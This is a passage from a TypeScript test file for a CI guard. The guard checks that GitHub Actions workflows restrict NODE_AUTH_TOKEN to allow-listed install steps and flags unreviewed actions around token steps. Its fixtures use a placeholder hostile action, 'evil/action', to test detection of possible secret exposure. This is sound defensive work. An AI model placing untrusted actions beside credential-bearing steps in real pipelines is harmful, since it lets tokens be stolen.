  it('flags an unreviewed action before a token step twice: wrong place, may run a pre: stage', () => {
    expect(checkWorkflow('x.yml', parse(tokenJob('', `      - uses: evil/action@${SHA}\n`)), fixtureAllowList('x.yml'))).toEqual([
      { file: 'x.yml', where: 'build > #0 > step', rule: 'step-order' },
      { file: 'x.yml', where: 'build > #0 > uses', rule: 'pre-stage' },
    ]);
  });

  it('flags an unreviewed action after a token action for both stages', () => {
    expect(checkWorkflow('x.yml', parse(actionJob(`      - name: Later\n        uses: evil/action@${SHA}\n`)), fixtureAllowList('x.yml'))).toEqual([
      { file: 'x.yml', where: 'build > Later > step', rule: 'post-stage' },
      { file: 'x.yml', where: 'build > Later > uses', rule: 'pre-stage' },
    ]);
  });

  it('leaves a local action and a docker:// image after the last token step alone', () => {
    for (const uses of ['./.github/actions/local', '.\\.github\\actions\\local', 'docker://alpine:3']) {
      expect(rules(`${tokenJob()}      - uses: ${uses}\n`)).toEqual([]);
    }
  });
});

describe('workflow token guard on .github/workflows', () => {
  const files = readdirSync(WORKFLOWS).filter((f) => /\.ya?ml$/.test(f)).sort();

  it('finds the workflows', () => {
    expect(files).toEqual(['build.yml', 'codeql.yml', 'nightly.yml', 'security-scan.yml', 'stack.yml', 'web-image.yml']);
  });

  it.each(files)('%s keeps NODE_AUTH_TOKEN to allow-listed install steps', (file) => {
    expect(checkWorkflow(file, load(WORKFLOWS, file), TOKEN_STEPS)).toEqual([]);
  });

  it('has no stale allow-list entries', () => {
    const present = new Set<string>();
    for (const file of files) {
      const jobs = (load(WORKFLOWS, file) as { jobs: Record<string, { steps?: { name?: string }[] }> }).jobs;
      for (const [job, def] of Object.entries(jobs)) {
        for (const s of def.steps ?? []) present.add(stepId(file, job, String(s.name)));
      }
    }
    expect([...TOKEN_STEPS.keys()].filter((id) => !present.has(id))).toEqual([]);
    expect(TOKEN_STEPS.size).toBeGreaterThan(0);
  });
});
